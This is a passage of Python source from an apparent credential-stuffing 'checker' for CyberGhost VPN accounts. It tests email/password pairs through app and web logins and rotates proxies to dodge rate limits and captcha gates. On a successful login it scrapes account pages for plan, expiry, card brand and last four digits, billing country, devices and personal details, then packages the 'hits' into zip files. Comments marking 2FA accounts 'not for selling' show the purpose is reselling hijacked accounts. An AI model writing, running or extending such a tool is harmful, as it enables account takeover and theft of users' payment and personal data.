                     "Origin": BASE,
                     "X-Requested-With": "XMLHttpRequest"},
            timeout=25)
    except Exception as exc:
        name = type(exc).__name__.lower()
        verdict = ("network_timeout" if "timeout" in name
                   else "network_error")
        return _fail(verdict,
                     "CyberGhost login network error (%s)."
                     % type(exc).__name__, email)
    status = resp.status_code
    text = resp.text or ""
    low = text.lower()
    if status == 429:
        return _fail("rate_limited",
                     "CyberGhost rate-limited login (429).",
                     email)
    if "captcha" in low or "recaptcha" in low and \
            status not in (200,):
        if "invalid credentials" not in low:
            return _fail("captcha",
                         "CyberGhost captcha required — "
                         "password NOT proven wrong.", email)
    if status == 400 and "invalid credentials" in low:
        # Invisible-reCAPTCHA gate: identical reply for a
        # known-valid account and a nonexistent dummy when
        # no g-recaptcha-response token is sent (proven
        # 2026-12-15). Password NOT proven wrong.
        return _fail("captcha",
                     "CyberGhost invisible reCAPTCHA gate "
                     "(Invalid credentials without captcha "
                     "token) — password NOT proven wrong.",
                     email)
    if any(w in low for w in _PROBLEM_WORDS) and \
            status not in (200,):
        cap = build_capture(email, [text],
                            live_check="login rejected: "
                                       "account problem")
        cap["problem"] = True
        return {"alive": True, "verdict": "problem",
                "detail": "CyberGhost account problem "
                          "(suspended/banned/locked).",
                "email": email, "capture": cap, "token": None}
    if status not in (200, 201, 302):
        cls = sc.classify_error(SERVICE, status, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("login_rejected",
                     "CyberGhost login HTTP %s." % status,
                     email)
    # Login ok. Subscription truth from account pages only.
    pages, notes = [], ["login ok"]
    redirect = None
    body = sc.resp_json(resp)
    if isinstance(body, dict):
        redirect = body.get("redirect")
    if redirect and any(w in str(redirect).lower() for w in
                        ("two-factor", "two_factor", "2fa",
                         "otp", "verify")):
        cap = build_capture(email, pages,
                            live_check="login ok; 2FA required")
        cap["twofa"] = True
        return {"alive": True, "verdict": "twofa",
                "detail": "CyberGhost 2FA required — not for "
                          "selling.",
                "email": email, "capture": cap, "token": None}
    seen_paths = set()
    queue = list(_ACCOUNT_PATHS)
    while queue and len(seen_paths) < 14:
        path = queue.pop(0)
        if path in seen_paths:
            continue
        seen_paths.add(path)
        try:
            rr = sc.request(s, "get", BASE + path, timeout=20)
            if rr.status_code == 200 and "/login" not in \
                    str(getattr(rr, "url", "")):
                pages.append(rr.text or "")
                notes.append(path + " ok")
                for extra_path in _nav_paths(
                        [rr.text or ""], seen_paths):
                    if extra_path not in queue:
                        queue.append(extra_path)
        except Exception:
            continue
    cap = build_capture(email, pages,
                        live_check="; ".join(notes))
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "CyberGhost 2FA enabled — not for "
                          "selling.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "CyberGhost account problem.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "CyberGhost login ok.", "email": email,
            "capture": cap, "token": None}


def _check_once(email, password, session=None):
    result = _check_app_once(email, password, session=session)
    if result.get("verdict") in ("network_timeout",
                                 "network_error",
                                 "rate_limited",
                                 "login_rejected"):
        web = _check_web_once(email, password, session=session)
        if web.get("alive") or web.get("verdict") not in (
                "captcha", "bot_blocked"):
            return web
    return result


def check_cyberghost_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session=session)
    pool = _proxies()
    if not pool:
        return _check_once(email, password)
    last = None
    for _ in range(len(pool)):
        proxy = _next_proxy()
        if proxy is None:
            return last or _fail(
                "rate_limited",
                "CyberGhost egress pool cooling down.", email)
        last = _check_once(email, password,
                           session=_session(proxy))
        if last.get("verdict") not in ROTATE_VERDICTS:
            return last
        _mark_bad(proxy, last.get("verdict"))
    return last


def check_cyberghost_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "CyberGhost cookie check not supported; "
                 "use user:pass.")


def try_cyberghost_tv_login(code, accounts,
                            session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "CyberGhost has no TV code login."}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Premium proof", "premium_proof"),
    ("Subscription ID", "subscription_id"),
    ("Plan duration", "plan_duration"),
    ("Billing cycle", "billing_cycle"),
    ("Purchase date", "purchase_date"),
    ("Expiry", "expiry"), ("Days left", "days_left"),
    ("Next billing", "next_billing_date"),
    ("Renewal price", "renewal_price"),
    ("Discount", "discount"),
    ("Auto-renew", "auto_renew"), ("On Hold", "on_hold"),
    ("Cancelled", "cancelled"), ("Cancel date", "cancel_date"),
    ("Expired", "expired"), ("Trial", "trial"),
    ("Price", "price"), ("Currency", "currency"),
    ("Invoices", "invoices_count"),
    ("Transactions", "transactions_count"),
    ("Payment type", "payment_type"),
    ("Payment", "payment_method"),
    ("Card brand", "card_brand"), ("Card last4", "card_last4"),
    ("Card expiry", "card_expiry"),
    ("Billing country", "billing_country"),
    ("Devices", "devices_count"),
    ("Devices used", "devices_used"),
    ("Devices limit", "devices_limit"),
    ("Devices list", "devices_list"),
    ("Device platforms", "device_platforms"),
    ("Last device added", "last_device_added"),
    ("Dedicated IP", "dedicated_ip"),
    ("Dedicated IP status", "dedicated_ip_status"),
    ("Dedicated IP location", "dedicated_ip_location"),
    ("Addons", "addons"),
    ("Security Suite", "security_suite"),
    ("Antivirus", "antivirus"),
    ("Identity Guard", "identity_guard"),
    ("Smart DNS", "smart_dns"),
    ("Username", "username"), ("Name", "full_name"),
    ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Account ID", "account_id"),
    ("Country", "country"), ("Language", "language"),
    ("Timezone", "timezone"),
    ("Member since", "member_since"),
    ("2FA", "twofa"), ("2FA method", "twofa_method"),
    ("Password changed", "password_changed"),
    ("Problem", "problem"),
    ("Referral invites left", "referral_invites_left"),
    ("Referral free days", "referral_free_days"),
    ("Credits", "credits"),
    ("Extra fields", "extra_fields"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "days_left", "auto_renew", "on_hold",
            "cancelled", "trial", "price", "currency",
            "payment_method", "card_brand", "card_last4",
            "dedicated_ip", "next_billing_date",
            "renewal_price", "billing_cycle"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status",
      "is_premium", "plan_active", "premium_proof",
      "subscription_id", "plan_duration", "billing_cycle",
      "purchase_date", "expiry", "days_left",
      "next_billing_date", "renewal_price", "discount",
      "auto_renew", "on_hold", "cancelled", "cancel_date",
      "expired", "trial", "price", "currency")),
    ("Payment", "card", "💳",
     ("payment_type", "payment_method", "card_brand",
      "card_last4", "card_expiry", "billing_country",
      "invoices_count", "transactions_count", "credits")),
    ("Devices & Addons", "shield", "🛡️",
     ("devices_count", "devices_used", "devices_limit",
      "devices_list", "device_platforms",
      "last_device_added", "dedicated_ip",
      "dedicated_ip_status", "dedicated_ip_location",
      "addons", "security_suite", "antivirus",
      "identity_guard", "smart_dns")),
    ("Account", "user", "👤",
     ("username", "full_name", "email_masked",
      "email_verified", "account_id", "country",
      "language", "timezone", "member_since", "twofa",
      "twofa_method", "password_changed", "problem",
      "referral_invites_left", "referral_free_days")),
    ("Extra", "list", "🧾", ("extra_fields",)),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA,
                            mailpass)


def format_cyberghost_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_cyberghost_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail,
                             CMD)


def format_cyberghost_progress(done, total, hits=0, premium=0,
                               free=0, failed=0,
                               stage="checking", skipped=0,
                               elapsed_s=None, last_hits=None,
                               bad=None, errors=None, on_hold=0,
                               expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total,
                              hits, premium, free, failed,
                              stage, skipped,
                              elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_cyberghost_summary(results, total, meta=None,
                              stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
